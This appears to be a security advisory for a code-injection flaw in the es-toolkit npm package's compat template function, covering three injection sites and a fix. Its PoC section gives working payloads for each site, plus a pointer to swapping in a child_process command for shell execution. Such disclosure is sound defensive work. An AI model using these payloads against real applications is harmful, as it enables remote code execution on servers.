---
id: "ghsa-mc5p-3gj7-h877"
title: "GHSA-mc5p-3gj7-h877: es-toolkit `compat` `template` compiles attacker-controlled options into executable source (three injection sites)"
aliases:
  - "GHSA-mc5p-3gj7-h877"
  - "CVE-2026-144776"
order: 79738777
ghsa:
  id: "GHSA-mc5p-3gj7-h877"
  severity: "HIGH"
  published: "2026-12-22T18:43:31Z"
  modified: "2026-12-22T18:43:32Z"
  ecosystems:
    - "npm"
  packages:
    - "es-toolkit"
  cwes:
    - "CWE-1336"
    - "CWE-94"
    - "CWE-95"
---

# GHSA-mc5p-3gj7-h877: es-toolkit \`compat\` \`template\` compiles attacker-controlled options into executable source (three injection sites)

| Field | Value |
| --- | --- |
| Advisory | GHSA-mc5p-3gj7-h877 |
| Aliases | CVE-2026-144776 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-1336](https://cwe.mitre.org/data/definitions/1336.html), [CWE-94](https://cwe.mitre.org/data/definitions/94.html), [CWE-95](https://cwe.mitre.org/data/definitions/95.html) |
| Published | 2026-12-22T18:43:31Z |
| Modified | 2026-12-22T18:43:32Z |
| Reviewed by GitHub | 2026-12-22T18:43:31Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | es-toolkit | introduced 1.26.0, fixed 1.53.1 |  |

## Details

##### Summary

`template` in `es-toolkit/compat` assembles the body of a JavaScript function as
a string and compiles it with `new Function`. Three separate values taken from
the caller's `options` object are spliced into that source with no validation:

1. **`options.variable`** — spliced into the generated function's parameter list
2. **the keys of `options.imports`** — passed to `new Function` as parameter names
3. **`options.sourceURL`** — placed in a `//# sourceURL=` line comment, with only
   `\r` and `\n` stripped

An application that lets untrusted input reach any one of these options gives the
attacker arbitrary JavaScript execution. In every case the injected code runs at
**compile time**, during the `template(...)` call itself, before the returned
template function is ever invoked with data.

The three sites are reported together because they share one sink
(`src/compat/string/template.ts:187`) and one fix strategy: validate or
neutralise every option-derived value before it reaches source position.

lodash tracks these separately: site 1 is **CVE-2021-23337**
([GHSA-35jh-r3h4-6jhm](https://github.com/advisories/GHSA-35jh-r3h4-6jhm),
CVSS 7.2), site 2 is **CVE-2026-4800**
([GHSA-r5fr-rjxr-66jc](https://github.com/advisories/GHSA-r5fr-rjxr-66jc),
CVSS 8.1), and site 3 has no CVE because lodash hardened it proactively in
4.17.21. **None of the three is fixed in es-toolkit as of 1.51.0.**  Fixed in 1.53.1.

##### Details

All three sites feed a single `new Function` call:

```ts
// src/compat/string/template.ts:187
const result = attempt(() => new Function(...importsKeys, `${sourceURL}return ${compiledFunction}`)(...importValues));
```

Note that the constructed function is invoked immediately, which is what turns
each injection into execution rather than a latent payload.

###### Site 1 — `options.variable`

```ts
// src/compat/string/template.ts:179-185
const compiledFunction = `function(${options.variable || 'obj'}) {
  let __p = '';
  ${options.variable ? '' : 'if (obj == null) { obj = {}; }'}

  ${options.variable ? source : `with(obj) {\n${source}\n}`}
  return __p;
}`;
```

`options.variable` is interpolated verbatim into the parameter position. A value
of `){ /* code */ }; with(obj` closes the parameter list, opens a body holding
attacker code, and re-opens a `with(obj` block so the rest of the generated
source still parses.

lodash 4.17.21 fixed this by rejecting `variable` values that are not plain
identifiers.

###### Site 2 — keys of `options.imports`

```ts
// src/compat/string/template.ts:172-173
const importsKeys = Object.keys(imports);
const importValues = Object.values(imports);
```

`new Function(...)` parses its leading arguments as a parameter list, so each key
lands in source position. JavaScript allows default-value expressions in a
parameter list, so a key such as `x = (/* code */)` is parsed as a parameter with
a default, and that expression is evaluated when the function is called — which
`template` does immediately.

This site is easy to miss when hardening, because the *values* of `imports` are
the obvious attack surface and are handled safely; it is the *keys* that reach
source position. No identifier validation is applied to `importsKeys` anywhere.

###### Site 3 — `options.sourceURL`

```ts
// src/compat/string/template.ts:175-177
const sourceURL = `//# sourceURL=${
  options.sourceURL ? String(options.sourceURL).replace(/[\r\n]/g, ' ') : `es-toolkit.templateSource[${Date.now()}]`
}\n`;
```

The character class `[\r\n]` covers only CR and LF. Per ECMA-262 the
LineTerminator production also includes **U+2028 LINE SEPARATOR** and **U+2029
PARAGRAPH SEPARATOR**, and a `SingleLineComment` runs to the next
LineTerminator — so either character terminates the `//# sourceURL=` comment and
returns the parser to source position.

lodash fixed the same sink in 4.17.21 by normalising *all* whitespace, and its
source comment states the reasoning directly:

```js
// lodash 4.17.21, lodash.js:14868-14874
// Use a sourceURL for easier debugging.
// The sourceURL gets injected into the source that's eval-ed, so be careful
// to normalize all kinds of whitespace, so e.g. newlines (and unicode versions of it) can't sneak in
// and escape the comment, thus injecting code that gets evaled.
var sourceURL = '//# sourceURL=' +
  (hasOwnProperty.call(options, 'sourceURL')
    ? (options.sourceURL + '').replace(/\s/g, ' ')
    : ...
```

JavaScript's `\s` class matches U+2028 and U+2029, so changing
`replace(/[\r\n]/g, ' ')` to `replace(/\s/g, ' ')` brings es-toolkit in line with
lodash and closes this site.

##### PoC

```sh
npm install es-toolkit@1.51.0
```

Each snippet is independent; run in a fresh process.

```js
// Site 1 - options.variable
const { template } = require('es-toolkit/compat');
template('', { variable: '){ globalThis.PWNED = process.pid }; with(obj' })();
console.log('executed:', globalThis.PWNED !== undefined, '| pid:', globalThis.PWNED);
// es-toolkit 1.51.0: executed: true | pid: 47743
```

```js
// Site 2 - keys of options.imports
const { template } = require('es-toolkit/compat');
template('', { imports: { 'x = (globalThis.PWNED = process.pid)': undefined } })();
console.log('executed:', globalThis.PWNED !== undefined, '| pid:', globalThis.PWNED);
// es-toolkit 1.51.0: executed: true | pid: 47744
```

```js
// Site 3 - options.sourceURL, escaping the comment with U+2029
const { template } = require('es-toolkit/compat');
template('hi', { sourceURL: 'a.js\u2029globalThis.PWNED = process.pid\u2029//' })();
console.log('executed:', globalThis.PWNED !== undefined, '| pid:', globalThis.PWNED);
// es-toolkit 1.51.0: executed: true | pid: 47745
```

U+2028 works identically at site 3:

```js
const { template } = require('es-toolkit/compat');
template('hi', { sourceURL: 'a.js\u2028globalThis.PWNED_2028 = 1\u2028//' })();
console.log(globalThis.PWNED_2028); // 1
```

Negative control for site 3 — the two characters that *are* stripped:

```js
const { template } = require('es-toolkit/compat');
template('hi', { sourceURL: 'a.js\nglobalThis.PWNED_NL = 1\n//' })();
console.log(globalThis.PWNED_NL); // undefined  (\n is replaced with a space)
```

Site 3's payloads use `\u2028` / `\u2029` escape sequences inside ordinary
JavaScript string literals, so every snippet above is copy-pasteable as plain
ASCII.

All five snippets verified on 1.51.0. Note that sites 1 and 2 fire even though
the template string is empty and the compiled template is called with no data.
Replacing any payload with `require('child_process').execSync('id')` gives
command execution in a Node process.

##### Impact

Code injection / arbitrary code execution in the JavaScript context that
compiles the template. In Node.js this is full remote code execution on the
server — the injected code has access to `require`, `process` and the
filesystem. In a browser bundle it is script execution in the page's origin.

An application is affected whenever any part of the `options` object handed to
`template` derives from untrusted input. Realistic paths to each site:

- **`variable`** and **`imports`** — a templating or theming feature where a
  stored template record carries its own render options, or an API that accepts
  template settings alongside a template body.
- **`sourceURL`** — the broadest exposure of the three, because `sourceURL` is a
  *debugging* option whose value is naturally derived from a template's name,
  path or record id. Code that renders user-uploaded or database-stored
  templates and sets `sourceURL` to the template's filename for stack-trace
  readability is directly exploitable by anyone who can control that name.

Because the code runs at compile time, merely *preparing* a template is enough;
an application that compiles templates ahead of use, or that compiles and
discards on a validation path, is still exploitable.

Only `es-toolkit/compat` is affected; the modern root entry (`es-toolkit`) does
not export `template`.

## References

- WEB: <https://github.com/toss/es-toolkit/security/advisories/GHSA-mc5p-3gj7-h877>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-144776>
- WEB: <https://github.com/toss/es-toolkit/commit/7204b9b47cfb07e1ada0b0aa6d089660d1b51693>
- PACKAGE: <https://github.com/toss/es-toolkit>
- WEB: <https://github.com/toss/es-toolkit/releases/tag/v1.53.1>
- WEB: <https://vuldb.com/cve/CVE-2026-144776>
- WEB: <https://vuldb.com/submit/1083877>
- WEB: <https://vuldb.com/vuln/449626>
